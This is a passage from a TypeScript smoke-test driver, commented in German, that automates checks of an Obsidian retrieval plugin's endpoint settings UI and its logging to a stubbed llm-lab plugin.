    const hilfe = await settings.evaluate<{ name: string; knopf: boolean; bug: boolean } | null>(`
      const c = document.querySelector(".vertical-tab-content");
      const z = c && c.querySelector(".setting-item");
      if (!z) return null;
      const n = z.querySelector(".setting-item-name");
      return { name: n ? n.textContent : "", knopf: Boolean(z.querySelector("button")), bug: Boolean(z.querySelector(".clickable-icon")) };
    `);
    record("Hilfe-Zeile ist die erste Zeile im Einstellungs-Tab",
      hilfe !== null && /^(Help|Hilfe)$/.test(hilfe.name) && hilfe.knopf && hilfe.bug,
      JSON.stringify(hilfe));
    const shotDir = process.env.SMOKE_SHOT_DIR;
    if (shotDir) writeFileSync(`${shotDir}/hilfe-zeile.png`, await capture(settings));
    // Auf abgeschlossene Proben warten: ein toter Endpunkt läuft in einen 5-s-Timeout,
    // ein zu früher Blick liest „prüfe…" und meldet einen Fehler, der keiner ist.
    const readRowsSettled = async (): Promise<Row[]> => {
      const deadline = Date.now() + 20_000;
      let last: Row[] = [];
      for (;;) {
        last = await settings!.evaluate<Row[]>(READ_ROWS);
        const pending = last.filter(r => isChecking(r.state)).length;
        if (pending === 0 || Date.now() > deadline) return last;
        await new Promise(r => setTimeout(r, 750));
      }
    };
    const rows = await readRowsSettled();
    record("Endpunkt-Zeilen gefunden", rows.length > 0, `${rows.length} Zeilen`);
    if (rows.length === 0) throw new Error("Keine .okit-ep-row im DOM — falscher Tab?");

    const listNames = ["Embedding", "Chat"];
    console.log("\n  Zeilen wie gerendert:");
    for (const r of rows) {
      const list = listNames[r.listIndex] ?? `Liste ${r.listIndex}`;
      console.log(`    [${list}] ${r.url || "(leer/Adder)"} → ${r.state === null ? "(keine Zustandszeile)" : `"${r.state}"`} · ${r.buttonCount} Knöpfe`);
    }
    console.log("");

    const withState = rows.filter(r => r.state !== null);
    const lists = [...new Set(withState.map(r => r.listIndex))];

    // --- 3. Knopf-Verteilung (in der Liste mit den meisten Zeilen) -----------
    // Die Chat-Liste ist die zweite gerenderte Gruppe. Sie trägt den Klick-Test, weil
    // nur für sie die Reihenfolge gesichert und zurückgeschrieben wird (savedChatOrder).
    const CHAT_LIST = 1;
    const chatRows = withState.filter(r => r.listIndex === CHAT_LIST);
    const testRows = chatRows.length >= 2
      ? chatRows
      : (lists.map(li => withState.filter(r => r.listIndex === li)).sort((a, b) => b.length - a.length)[0] ?? []);
    const inChatList = testRows === chatRows;
    const first = testRows[0];
    const second = testRows[1];
    // Gezielt nach dem Icon suchen statt Knöpfe zu zählen: die Zeile trägt je nach
    // Ladezustand zusätzlich einen „Modelle abrufen"-Knopf, eine Anzahl sagt also nichts.
    record(
      "Zeile 1 trägt keinen Prioritäts-Knopf",
      first ? !first.hasPriorityButton : false,
      first ? (first.hasPriorityButton ? "Knopf vorhanden — die i>0-Bedingung greift nicht" : "korrekt ohne") : "keine Zeile mit Zustand",
    );
    if (second) {
      record(
        "Zeile 2 trägt den Prioritäts-Knopf",
        second.hasPriorityButton,
        second.hasPriorityButton ? `Icon: ${second.priorityIconClass}` : `nicht gefunden · Icons: ${second.buttonIcons.join(", ")}`,
      );
      // Der Prüfpunkt, der statisch nicht zu klären war: Obsidian bündelt Lucide, ohne die
      // Namen zu exportieren, und `setIcon` rendert einen unbekannten Namen kommentarlos
      // als NICHTS — ein unsichtbarer, aber klickbarer Knopf. Gemessen wird deshalb das
      // gerenderte SVG, nicht eine API-Auskunft über den Namen: nur das Ergebnis zählt.
      const iconOk = (second.priorityIconClass ?? "").includes(PRIORITY_ICON);
      record(
        `Icon "${PRIORITY_ICON}" rendert tatsächlich ein SVG`,
        iconOk,
        iconOk
          ? (second.priorityIconClass ?? "")
          : `KEIN SVG — Obsidians Lucide kennt den Namen nicht. Auf "${FALLBACK_ICON}" wechseln (setIcon in buildEndpointList).`,
      );
    } else {
      // Kein ✗: mit nur einer Zeile gibt es nichts zu messen. Bis 2026-09-03 zaehlte das als
      // Fehlschlag und hielt jede Bilanz im Arbeitsvault dauerhaft rot — der Staging-Vault traegt
      // deshalb zwei Zeilen je Liste (docs/images/fixture/plugin/settings.json).
      unmeasured("Zeile 2 trägt den Prioritäts-Knopf", "nur eine Endpunkt-Zeile konfiguriert — nicht prüfbar");
      unmeasured(`Icon "${PRIORITY_ICON}" rendert tatsächlich ein SVG`, "braucht eine zweite Endpunkt-Zeile");
    }

    // --- 4. Zustandstexte ---------------------------------------------------
    // PRO LISTE prüfen: Embedding und Chat haben je einen aktiven Endpunkt. Global gezählt
    // wären zwei „aktiv" ein Fehlalarm.
    for (const li of lists) {
      const inList = withState.filter(r => r.listIndex === li);
      const V = li === CHAT_LIST ? LK : L;
      const activeRows = inList.filter(r => r.state === V.active);
      const reachable = inList.filter(r => r.state !== V.unreachable && r.state !== V.checking);
      const name = listNames[li] ?? `Liste ${li}`;
      // Ist gar nichts erreichbar, ist „keine aktive Zeile" die ehrliche Anzeige, kein Fehler.
      const expected = reachable.length === 0 ? 0 : 1;
      record(
        `${name}: genau eine Zeile als aktiv markiert (keine, wenn nichts erreichbar ist)`,
        activeRows.length === expected,
        activeRows.length === 1 ? `„${activeRows[0].url}"` : `${activeRows.length} aktive Zeilen von ${inList.length}`,
      );
    }
    // Die erwarteten Zustandstexte kommen aus DEM Woerterbuch, das die Oberflaeche gerade
    // benutzt — nicht aus fest verdrahtetem Deutsch. Vorher pruefte der Treiber hart gegen
    // „aktiv"/„nicht erreichbar" und wurde auf einer englisch gestellten Instanz dreimal rot,
    // ohne dass am Produkt etwas fehlte (gemessen von der llm-lab-Session am 2026-08-30: 25/30
    // statt 27/30). Bemerkenswert daran: dieses Repo hat vier i18n-Waechter fuer den
    // Produktcode — nur der PRUEFSTAND wurde nie gegen dieselbe Regel gehalten.
    const escape = (x: string) => x.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
    const regexOf = (V: typeof L): RegExp => new RegExp("^(" + [
      escape(V.active),
      escape(V.standby).replace("\\{0\\}", "\\d+"),
      escape(V.unreachable),
      escape(V.skippedModel),
      escape(V.searchOnly),
      escape(V.checking),
    ].join("|") + ")$");
    const zustandsRegex = { embedding: regexOf(L), chat: regexOf(LK) };
    const unknown = withState.filter(r => !(r.listIndex === CHAT_LIST ? zustandsRegex.chat : zustandsRegex.embedding).test(r.state ?? ""));
    record("Alle Zustandstexte sind bekannte Formulierungen", unknown.length === 0,
      unknown.length ? unknown.map(r => `"${r.state}"`).join(", ") : `${withState.length} Zeilen geprüft`);
    const stillProbing = withState.filter(r => isChecking(r.state));
    record("Alle Proben abgeschlossen", stillProbing.length === 0,
      stillProbing.length ? `${stillProbing.length} Zeilen noch bei „${L.checking}" — Timeout zu kurz?` : `${withState.length} Zeilen abgeschlossen`);

    // Diagnose-Titel (Task „Oberfläche einmal auf Englisch ansehen“, Punkt 4, Welle 35): die Statusanzeige einer Zeile trägt ihre Diagnose als `title`
    // (Kit-Text `endpoint-status-text`). Auf englischer Oberfläche (die Zweitinstanz startet mit `--lang=en-US`) darf darin kein deutsches Wort stehen.
    const diagnose = await settings.evaluate<{ lang: string; titel: string[] }>(`
      const attr = (el) => [el.getAttribute("title"), el.getAttribute("aria-label")].filter(Boolean).join(" | ");
      return { lang: document.documentElement.lang, titel: [...document.querySelectorAll(".okit-ep-row .okit-ep-status")].map(attr).filter(Boolean) };
    `);
    if (!/^en/i.test(diagnose.lang)) unmeasured(DIAGNOSE_TITEL_PUNKT, `Oberfläche steht auf „${diagnose.lang}“, nicht auf Englisch`);
    else if (diagnose.titel.length === 0) unmeasured(DIAGNOSE_TITEL_PUNKT, "keine Statusanzeige mit Titel (alle Zeilen erreichbar oder noch ohne Probe)");
    else {
      const deutsch = diagnose.titel.filter(x => /[äöüß]|\b(nicht|erreichbar|Verbindung|Adresse|Netzwerk|Zeitüberschreitung)\b/.test(x));
      record(DIAGNOSE_TITEL_PUNKT, deutsch.length === 0, deutsch.length ? `deutsch: ${deutsch.map(x => `„${x}“`).join(", ")}` : `${diagnose.titel.length} Titel englisch, z. B. „${diagnose.titel[0]}“`);
    }

    // --- 5. Layout ----------------------------------------------------------
    const layoutRow = withState.find(r => r.stateWidthRatio !== null);
    record(
      "Zustandszeile bricht auf volle Breite um",
      layoutRow ? (layoutRow.stateWidthRatio ?? 0) >= 95 : false,
      layoutRow ? `${layoutRow.stateWidthRatio}% der Zeilenbreite` : "nicht messbar",
    );
    record(
      "Zustandszeile steht unter den Feldern",
      layoutRow ? layoutRow.stateTopBelowFields === true : false,
      layoutRow ? String(layoutRow.stateTopBelowFields) : "nicht messbar",
    );
    const withWarn = withState.filter(r => r.warnIconBelowState !== null);
    if (withWarn.length) {
      const misplaced = withWarn.filter(r => r.warnIconBelowState === true);
      record(
        "Warn-/Schlüssel-Icons bleiben in der Feldzeile",
        misplaced.length === 0,
        misplaced.length ? `${misplaced.length} Zeile(n) mit Icon unter dem Text (order-Fix wirkt nicht)` : `${withWarn.length} Zeile(n) geprüft`,
      );    } else {
      // Der Gegenstand fehlt: keine Zeile trägt ein Warn- oder Schlüssel-Icon (die Fixture-Zeilen tragen weder Schlüssel noch
      // Warnung). Der alte Treiber ließ den Punkt dann still weg; er gehört als „nichts gemessen“ in die Bilanz.
      unmeasured("Warn-/Schlüssel-Icons bleiben in der Feldzeile", "keine Zeile mit Warn- oder Schlüssel-Icon in dieser Konfiguration (die Fixture hat keinen Schlüssel)");
    }

    // --- 6. Klick: zuerst verwenden -----------------------------------------
    if (second && second.hasPriorityButton && inChatList) {
      savedChatOrder = await main.evaluate<string[]>(`
        return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.chatEndpoints.map(e => e.url);
      `);
      const beforeUrl = second.url;
      // Die Zeile über ihre URL treffen, nicht über den Index: die Adder-Zeilen und die
      // zweite Liste verschieben jede Index-Rechnung.
      await settings.evaluate(`
        const wanted = ${JSON.stringify(beforeUrl)};
        // Dieselbe Listenzuordnung wie READ_ROWS (Eltern-Container in Reihenfolge des ersten
        // Auftretens): dieselbe URL steht im Fixture in Embedding- UND Chat-Liste, die erste
        // Treffer-Zeile war die Embedding-Zeile ohne Prioritäts-Knopf (Welle 14).
        const parents = [];
        const rows = [...document.querySelectorAll(".okit-ep-row")].filter(r => {
          const p = r.parentElement;
          let idx = parents.indexOf(p);
          if (idx === -1) { parents.push(p); idx = parents.length - 1; }
          return idx === ${second.listIndex};
        });
        const target = rows.find(r => {
          const input = r.querySelector('input[type="text"]');
          return input && input.value === wanted;
        });
        if (!target) throw new Error("Zeile nicht mehr gefunden: " + wanted);
        const svg = target.querySelector('svg[class*="arrow-up-to-line"], svg[class*="chevrons-up"]');
        if (!svg) throw new Error("Kein Prioritäts-Knopf in der Zeile");
        svg.closest("div").click();
      `);
      // Auf die tatsächliche Umordnung warten, nicht auf eine Pauschalfrist: der Klick
      // löst reconnect() aus, das jeden konfigurierten Endpunkt pingt — drei tote Einträge
      // sind bis zu 15 s. Wer vorher liest, sieht das ALTE DOM und hält den Klick für
      // wirkungslos (genau dieser Fehlalarm, 2026-08-05).
      const after = await (async (): Promise<Row[]> => {
        const deadline = Date.now() + 30_000;
        let last: Row[] = [];
        for (;;) {
          last = await readRowsSettled();
          const inList = last.filter(r => r.listIndex === second.listIndex && r.state !== null);
          if (inList[0]?.url === beforeUrl || Date.now() > deadline) return last;
          await new Promise(r => setTimeout(r, 750));
        }
      })();
      const afterInList = after.filter(r => r.listIndex === second.listIndex && r.state !== null);
      const top = afterInList[0];
      const movedToTop = top?.url === beforeUrl;
      record("Klick setzt die Zeile an die Spitze", movedToTop,
        movedToTop ? `„${beforeUrl}" steht auf Platz 1` : `Platz 1 ist „${top?.url}"`);
      record("Die nach oben geholte Zeile meldet danach ihren Zustand",
        !!top && top.state !== null && !isChecking(top.state),
        `„${top?.state}"`);
      record("Die nach oben geholte Zeile trägt keinen Prioritäts-Knopf mehr",
        !!top && !top.hasPriorityButton,
        top?.hasPriorityButton ? "Knopf noch da" : "korrekt entfernt");
    } else {
      const grund = inChatList ? "kein zweiter Chat-Endpunkt mit Knopf" : "Chat-Liste hat weniger als zwei Einträge";
      unmeasured("Klick setzt die Zeile an die Spitze", grund);
      unmeasured("Die nach oben geholte Zeile meldet danach ihren Zustand", grund);
      unmeasured("Die nach oben geholte Zeile trägt keinen Prioritäts-Knopf mehr", grund);
    }

    // --- 7. Rolle folgt dem Zeilen-Modell -----------------------------------
    // Regressionsschutz für eine Fehlerklasse, die zweimal auftrat: die Zustandszeile ist
    // ein Schnappschuss. Ein Modell-Commit ändert die Rolle (`skipped-model`), löst aber
    // bewusst kein Neuzeichnen aus — ohne Nachziehen behauptet die Zeile weiter, der
    // Endpunkt stünde nur hinten an, während der Guard ihn längst überspringt. Seit jede
    // Zeile ihr Modell traegt (kein globalModel/allowEmpty mehr, siehe endpoint-list),
    // wird nicht mehr ein Override entfernt, sondern auf ein ANDERES gelistetes Modell
    // gewechselt — dieselbe Bauart, nur ohne die inzwischen nicht mehr existierende
    // Leer-Option im Dropdown.
    const modelRow = withState.find(r => r.listIndex === 0 && r.modelValue);
    if (modelRow) {
      const original = modelRow.modelValue as string;
      const rowIndex = modelRow.index;
      const options = await settings!.evaluate<string[]>(`
        const row = [...document.querySelectorAll(".okit-ep-row")][${rowIndex}];
        const sel = row.querySelector("select");
        return sel ? [...sel.options].map(o => o.value) : [];
      `);
      const other = options.find(v => v && v !== original);
      if (other === undefined) {
        unmeasured("Rolle folgt dem Zeilen-Modell ohne Tab-Neuaufbau", "Endpunkt listet nur ein Modell — kein Wechsel möglich");
        unmeasured("Die Zeile, die nur die Suche bedient, heißt „für Suche genutzt“ statt „übersprungen“ und gilt nicht als aktiv", "Endpunkt listet nur ein Modell — kein Wechsel möglich");
      } else {
        let aktivBeiFremdem: string | null | undefined;
        const setModel = async (value: string): Promise<string | null> => {
          await settings!.evaluate(`
            const row = [...document.querySelectorAll(".okit-ep-row")][${rowIndex}];
            const sel = row.querySelector("select");
            if (!sel) throw new Error("Kein Modell-Dropdown in der Zeile");
            sel.value = ${JSON.stringify("__V__")};
            sel.dispatchEvent(new Event("change"));
            await new Promise(r => setTimeout(r, 4000));
          `.replace("__V__", value));
          const rows2 = await readRowsSettled();
          if (value !== original) {
            aktivBeiFremdem = await main.evaluate<string | null>(`return app.plugins.plugins["vault-retrieval"].activeEmbeddingEndpoint;`);
          }
          return rows2[rowIndex]?.state ?? null;
        };
        let withOther: string | null = null;
        let withOriginal: string | null = null;
        try {
          withOther = await setModel(other);
          withOriginal = await setModel(original);
        } finally {
          // Zeile IMMER auf das Original zurückstellen, auch wenn ein setModel oben wirft —
          // sonst hinterlässt ein fehlgeschlagener Lauf einen fremden Modellnamen in der
          // Konfiguration des Nutzers.
          const rows3 = await readRowsSettled();
          if (rows3[rowIndex]?.modelValue !== original) await setModel(original);
        }
        record(
          "Rolle folgt dem Zeilen-Modell ohne Tab-Neuaufbau",
          // Gegen das Woerterbuch der LAUFENDEN Oberflaeche, nicht gegen festes Deutsch — dieselbe
          // Fehlerklasse wie der Sprachbefund vom 2026-08-30 (drei falsch-rote Zustandstexte).
          withOther === L.searchOnly && withOriginal !== L.searchOnly,
          `mit fremdem Modell „${withOther}" · zurück „${withOriginal}"`,
        );
        // Die Zeile bedient mit fremdem Modell weiter die Suche (der Guard sperrt nur das Schreiben): „übersprungen“ wäre falsch, „aktiv“ auch.
        record(
          "Die Zeile, die nur die Suche bedient, heißt „für Suche genutzt“ statt „übersprungen“ und gilt nicht als aktiv",
          withOther === L.searchOnly && withOther !== L.skippedModel && withOther !== L.active && aktivBeiFremdem === null,
          `Rolle „${withOther}" · activeEmbeddingEndpoint ${JSON.stringify(aktivBeiFremdem)}`,
        );
      }
    } else {
      unmeasured("Rolle folgt dem Zeilen-Modell ohne Tab-Neuaufbau", "kein Embedding-Endpunkt mit Modell konfiguriert");
      unmeasured("Die Zeile, die nur die Suche bedient, heißt „für Suche genutzt“ statt „übersprungen“ und gilt nicht als aktiv", "kein Embedding-Endpunkt mit Modell konfiguriert");
    }

    // --- 7b. llm-lab-Meldestrecke (KONSUMENTEN-Seite) -----------------------
    // Spiegelbild zu `llm-lab/scripts/gui-smoke.ts`: dort spielt der Treiber den Konsumenten,
    // um den Anbieter zu pruefen. Hier haengt er ein Lab-Stub ein und prueft, was vault-rag
    // tatsaechlich sendet — genau die Haelfte, die uns gehoert. Ob das echte Lab die Zeile
    // dann speichert, filtert oder verwirft, ist dessen Zusage und dessen Smoke.
    //
    // Warum ein Stub und kein installiertes Lab: die Zusage lautet "wir rufen readLabApi(app)
    // ?.log(...) mit diesen Feldern". Ein installiertes Lab wuerde diese Zusage nicht schaerfer
    // pruefen, aber den Lauf an eine fremde Installation binden — und CORE-TEST-02 (b) verlangt
    // die Verdrahtung getrackt im Repo, das sie besitzt.
    //
    // Ist ein ECHTES Lab installiert, wird nichts eingehaengt: der Smoke darf dessen
    // Aufzeichnung nicht mit Testzeilen verunreinigen.
    //
    // Ein Objekt an diesem Slot ist aber NICHT automatisch ein echtes Lab — ein per Ctrl-C
    // abgebrochener vorheriger Lauf laesst genau hier den eigenen Stub stehen (der
    // Abbruch-Modul der Bruecke (`zustand`) faengt das fuer NEUE Abbrueche ab, ein Rest aus der Zeit VOR
    // dem Modul bzw. aus einem SIGKILL bleibt trotzdem moeglich). Ohne Unterscheidung liest
    // `labReal` den eigenen Stub als "echtes Lab installiert" und ueberspringt seinen ganzen
    // Zweig — still, ~15 Pruefpunkte (Dach-Task „Kein GUI-Smoke-Treiber raeumt bei Ctrl-C auf").
    // Der Marker `__vaultRagSmokeStub` (gesetzt beim Einhaengen weiter unten) macht das laut.
    const labInfo = await main.evaluate<{ present: boolean; ownStub: boolean }>(`
      const p = app.plugins.plugins["llm-lab"];
      return { present: !!p, ownStub: !!(p && p.__vaultRagSmokeStub) };
    `);
    const leftoverStub = labInfo.present && labInfo.ownStub;
    record("Kein liegen gebliebener llm-lab-Stub aus einem abgebrochenen Lauf",
      !leftoverStub,
      leftoverStub
        ? "eigener Stub im Renderer gefunden und entfernt — vermutlich Ctrl-C/Crash im vorigen Lauf vor dessen Aufraeumen; dieser Lauf faehrt normal weiter"
        : "kein Stub-Rest im Renderer");
    if (leftoverStub) {
      await main.evaluate(`
        delete app.plugins.plugins["llm-lab"];
        delete window.__vaultRagLabSeen;
        delete window.__vaultRagLabBaseline;
      `);
    }
    const labReal = leftoverStub ? false : labInfo.present;
    if (labReal) {
      // EIN Skip-Eintrag je nicht gelaufenem Pruefpunkt, nicht einer fuer den Block: die Bilanz soll
      // sagen, wie viele Punkte fehlen, nicht wie viele Abschnitte. Am 2026-09-02 verbarg genau
      // diese Zeile 15 von 40 Punkten hinter einem einzigen Gedankenstrich.
      const grund = "echtes llm-lab installiert — der Smoke hängt kein Stub ein, um dessen Aufzeichnung nicht zu verfälschen; im Staging-Vault (ohne llm-lab) fahren";
      for (const name of LAB_PRUEFPUNKTE) unmeasured(name, grund);
    } else {
      // Den Chat-Endpunkt AUFWAERMEN, bevor ein Pruefpunkt an seiner Antwort haengt: LM Studio
      // laedt das Modell erst beim ersten Request (JIT) und entlaedt es nach Leerlauf wieder;
      // bei 27B dauert das laenger als die 180-s-Frist des Chat-Punkts — der meldete „Antwort
      // blieb aus", waehrend der ZWEITE Chat desselben Laufs in Sekunden kam (2026-09-03).
      // Ladezeit ist Umgebung, kein Befund; sie gehoert deshalb vor den Punkt und ins Protokoll.
      // Auf der NODE-Seite, nicht im Renderer: von dort scheitert `fetch` am CORS-Preflight
      // (LM Studio ohne `--cors`; das Plugin selbst geht ueber `requestUrl`/XHR, die kein CORS
      // kennen), der erste Anlauf meldete „Failed to fetch" nach 2 s und waermte nichts.
      // Den Endpunkt nehmen, den das Plugin WIRKLICH benutzt (`llm.resolve()`), nicht
      // `chatEndpoints[0]`: der Klick-Pruefpunkt weiter oben hat die Liste umsortiert (den toten
      // Endpunkt an Platz 1), und zurueckgeschrieben wird erst im finally — der Warmup traf so
      // zweimal ECONNREFUSED, waehrend der Chat danach ueber den aktiven Endpunkt lief.
      const warmEp = await main.evaluate<{ url: string; model: string; apiKey?: string } | null>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const used = (await p.llm.resolve()).config;
        // chatEndpoints[0] traegt seit dem Schluesselbund keinen apiKey mehr: der Schluessel kommt aus der Aufloesung.
        const ep = (used && used.url) ? used : (p.settings.chatEndpoints || [])[0];
        return ep ? { url: ep.url, model: ep.model || "", apiKey: ep.apiKey } : null;
      `);
      const warmStart = Date.now();
      let warm = "kein Chat-Endpunkt konfiguriert";
      if (warmEp) {
        const headers: Record<string, string> = { "Content-Type": "application/json" };
        if (warmEp.apiKey) headers["Authorization"] = `Bearer ${warmEp.apiKey}`;
        try {
          const r = await fetch(`${warmEp.url.replace(/\/+$/, "")}/v1/chat/completions`, {
            method: "POST", headers, signal: AbortSignal.timeout(300_000),
            body: JSON.stringify({ model: warmEp.model, max_tokens: 1, messages: [{ role: "user", content: "ok" }] }),
          });
          warm = `HTTP ${r.status}`;
        } catch (e) {
          // `fetch failed` allein sagt nichts — der Grund steckt in `cause` (undici).
          const c = (e as { cause?: { code?: string; message?: string } }).cause;
          const cause = c ? ` (${c.code ?? c.message ?? "?"})` : "";
          warm = `Fehler: ${errorMessage(e)}${cause}`;
        }
      }
      console.log(`  (Chat-Endpunkt aufgewärmt: ${warm} nach ${Math.round((Date.now() - warmStart) / 1000)} s)`);

      const clientLabVersion = readConstant(CLIENT_LAB_FILE, "LAB_API_VERSION");
      if (clientLabVersion === null) throw new Error("LAB_API_VERSION nicht in src/vendor/kit-obsidian/lab-client.ts gefunden — der Stub braucht sie");
      labStubbed = true;   // fuers finally
      // Herkunft der apiVersion: der Stub liest sie aus dem vendorten Kit-Client `src/vendor/kit-obsidian/lab-client.ts` (LAB_API_VERSION; seit Welle 11 — davor `src/lab_client.ts`),
      // trägt also KEINE eigene Kopie mehr. Damit ist er per Bauart so alt wie der Client und kann
      // einen Bump nicht sehen — das leistet der Punkt „Der Lab-Client spricht dieselbe apiVersion
      // wie das echte llm-lab", der llm-labs Konstante aus dessen Quelltext gegenliest.
      // (Bis 2026-09-25 stand hier eine handgepflegte Zahl; der Rest dieses Absatzes ist die
      // Vorgeschichte.) Die apiVersion war eine VERTRAGSKOPIE — genau wie `lab_client.ts`s eigene
      // SUPPORTED_API_VERSION traegt sie den Stand von llm-labs LLM_LAB_API_VERSION
      // (src/plugin_api.ts) manuell nach und muss bei jedem Bump dort mitziehen. Aktueller
      // Stand: 4 (seit dem Bump vom 2026-09-03, hier nachgezogen 2026-09-25 — bis dahin
      // stand hier 3, und weil Stub und Client dieselbe Zahl trugen, lief der Punkt grün,
      // waehrend das echte llm-lab (4) den Client ausgesperrt haette). Vorher 3 (2026-08-30), 2 (431c23c).
      // Ein veralteter Wert hier faellt `readLabApi()`s strikten Vergleich
      // durch und laesst den Stub aussehen, als waere kein llm-lab installiert.
      await main.evaluate(`
        window.__vaultRagLabSeen = [];
        app.plugins.plugins["llm-lab"] = {
          __vaultRagSmokeStub: true,
          api: {
            apiVersion: ${clientLabVersion},
            status: () => ({ apiVersion: ${clientLabVersion}, recording: true }),
            log: (input) => { window.__vaultRagLabSeen.push(input); return "smoke-" + window.__vaultRagLabSeen.length; },
          },
        };
      `);

      // (1) Chat ueber die OBERFLAECHE — nicht ueber Plugin-Interna: der Punkt ist, dass der
      // trace-Parameter den ganzen Weg Panel → Chat-Fenster → ChatClient uebersteht.
      // ⚠️ Tippen und Senden sind ZWEI Schritte, und das ist der ganze Punkt.
      // das `input`-Ereignis des Textfelds bubbelt zur Fenster-Wurzel, dort entprellt `scheduleQuery` 400 ms, bevor das Kontext-Panel embedded und
      // sucht; `send` raeumt genau diesen Timer ab (chat_view.ts). Wer Text setzt und
      // sofort klickt, sendet also garantiert mit LEEREM Kontext — ein Zustand, den ein
      // Benutzer nie erzeugt, weil Tippen dauert. Der Treiber mass damit bis 2026-09-06 die
      // `contextPaths`-Haelfte unserer Lab-Zusage nie (aufgefallen im llm-lab-Lauf am
      // 2026-08-24, dort belegt — aber dort gehoert sie nicht hin, es ist unsere Zusage).
      //
      // Die Frage traegt deshalb zweierlei: Fachbegriffe, die im Fixture wirklich vorkommen
      // ("Semantic search", "Vector embeddings", "Cosine similarity" sind eigene Notizen),
      // damit die semantische Suche ueberhaupt Treffer hat — und die Ein-Wort-Auflage, damit
      // der Punkt nicht an der Antwortlaenge haengt.
      await main.evaluate(`
        await app.commands.executeCommandById("vault-retrieval:open-vault-chat");
        await new Promise(r => setTimeout(r, 800));
        const ta = document.querySelector(".okit-chat-input");
        ta.value = "Answer with exactly one word. Which note of mine covers vector embeddings and cosine similarity?";
        ta.dispatchEvent(new Event("input", { bubbles: true }));
      `);
      // Auf die Chips warten statt auf eine feste Frist: das Embedden der Frage geht ueber den
      // Endpunkt, und dessen Dauer ist Umgebung. 30 s reichen fuer einen lokalen Embedder mit
      // Abstand; laeuft keiner, bleibt die Liste leer und der Punkt sagt genau das.
      const chipsDa = await pollUntil(main,
        `return document.querySelectorAll(".vault-rag-ctx-chip").length > 0;`,
        30_000, 500).catch(() => false);
      // Basenames, nicht Pfade: die Chips zeigen `basename(p)` (context_panel.ts), der Trace
      // traegt volle Pfade. Der Vergleich laeuft deshalb ueber die Namen — Pinned-Chips tragen
      // zusaetzlich ein 📌, alle ein ✕ zum Entfernen.
      const panelChips = await main.evaluate<string[]>(`
        return [...document.querySelectorAll(".vault-rag-ctx-chip")]
          .map(c => (c.textContent || "").replace(/^\s*📌\s*/, "").replace(/\s*✕\s*$/, "").trim())
          .filter(Boolean);
      `);
      // ERST JETZT senden — mit gefuelltem Panel.
      await main.evaluate(`document.querySelector(".okit-chat-send").click();`);
      // Auf das ERGEBNIS warten, nie auf den Sende-Knopf: der durchlaeuft im selben Turn
      // mehrere Uebergaenge (Senden→Stop→Senden) und meldet zu frueh "fertig"
      // (_docs/LESSONS.md 2026-08-23, n=2). Die Ergebniszeile stellt nur ein fertiger Lauf her.
      const chatDone = await pollUntil(main,
        FERTIG_JS,
        CHAT_FRIST_MS, 1_000).catch(() => false);
      const chatTrace = await main.evaluate<{ n: number; last: Record<string, unknown> | null }>(`
        const seen = window.__vaultRagLabSeen;
        return { n: seen.length, last: seen.length ? seen[seen.length - 1] : null };
      `);
      const ct = chatTrace.last as { plugin?: string; feature?: string; ttftMs?: number; model?: string; latencyMs?: number } | null;
      record("Ein Chat über die Oberfläche meldet sich beim Lab",
        chatDone === true && ct?.plugin === "vault-retrieval" && ct?.feature === "chat",
        chatDone ? `plugin=${String(ct?.plugin)} · feature=${String(ct?.feature)} · model=${String(ct?.model)}` : `keine Ergebniszeile in ${CHAT_FRIST_MS / 1000} s — Warmup sagte „${warm}"; denkendes Modell ohne suppressThinking?`);
      // ttftMs trennt "Modell dachte lange" von "Verbindung stand nicht" — ohne den Wert ist
      // eine langsame Antwort in der Aufzeichnung nicht diagnostizierbar.
      record("Die Chat-Zeile trägt ttftMs und latencyMs",
        typeof ct?.ttftMs === "number" && typeof ct?.latencyMs === "number" && (ct.ttftMs ?? 0) <= (ct.latencyMs ?? 0),
        `ttftMs=${String(ct?.ttftMs)} · latencyMs=${String(ct?.latencyMs)}`);

      // apiVersion 4: eine Nutzer-Handlung, eine turnId. Der Chat ist hier genau eine Handlung.
      const turnIdChat = (chatTrace.last as { turnId?: unknown } | null)?.turnId;
      record("Die Chat-Zeile trägt eine turnId (apiVersion 4)",
        typeof turnIdChat === "string" && turnIdChat.length > 0, `turnId=${String(turnIdChat)}`);

      // Stub und Client sind gleich alt (der Stub liest die Version aus dem Client). Ob der Client
      // noch zum ECHTEN llm-lab passt, sagt nur dessen Quelltext — fehlt er, ist das „nichts
      // gemessen", nicht grün.
      const realLabVersion = readConstant(REAL_LAB_FILE, "LAB_API_VERSION");
      if (realLabVersion === null) {
        unmeasured("Der Lab-Client spricht dieselbe apiVersion wie das echte llm-lab",
          "llm-lab-Quelltext nicht gefunden (REAL_LAB_FILE) — nichts gemessen");
      } else {
        record("Der Lab-Client spricht dieselbe apiVersion wie das echte llm-lab",
          realLabVersion === clientLabVersion, `Client ${clientLabVersion} · llm-lab ${realLabVersion}`);
      }

      // Die zweite Haelfte der Lab-Zusage: WAS als Kontext mitging, nicht nur DASS gemeldet wurde.
      // Verglichen wird gegen das, was der Nutzer SIEHT (die Chips), nicht gegen eine zweite
      // Abfrage derselben Quelle — sonst prueft der Punkt die Funktion gegen sich selbst.
      // Bleiben die Chips aus, ist die naechste Frage immer dieselbe: Index oder Endpunkt?
      // Einmal nachsehen ist billiger, als den Lauf mit „keine Chips" zu beenden und raten zu
      // lassen — und `status()` ist synchron und netzfrei, kostet also nichts am Ergebnis.
      const ctxDiagnose = chipsDa ? "" : await main.evaluate<string>(`
        const api = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]?.api;
        const st = api ? api.status() : null;
        if (!st) return "Plugin-API nicht erreichbar";
        if (!st.indexed) return "Index NICHT geladen — daher kein Kontext (kein Befund am Chat)";
        if (st.reindexing) return "Voll-Reindex laeuft — Kontext waere unvollstaendig";
        return "Index geladen (" + st.noteCount + " Notizen) — dann haengt es am Embedding-Endpunkt";
      `).catch(() => "Diagnose fehlgeschlagen");
      const ctxPaths = (chatTrace.last as { contextPaths?: unknown } | null)?.contextPaths;
      const ctxListe = Array.isArray(ctxPaths) ? ctxPaths.map(String) : [];
      const chipsGedeckt = panelChips.length > 0
        && ctxListe.length === panelChips.length
        && panelChips.every(name => ctxListe.some(pfad => pfad.endsWith(`/${name}.md`) || pfad === `${name}.md`));
      record("Die Chat-Zeile trägt die Kontext-Pfade, die das Panel zeigt",
        chipsGedeckt,
        chipsDa
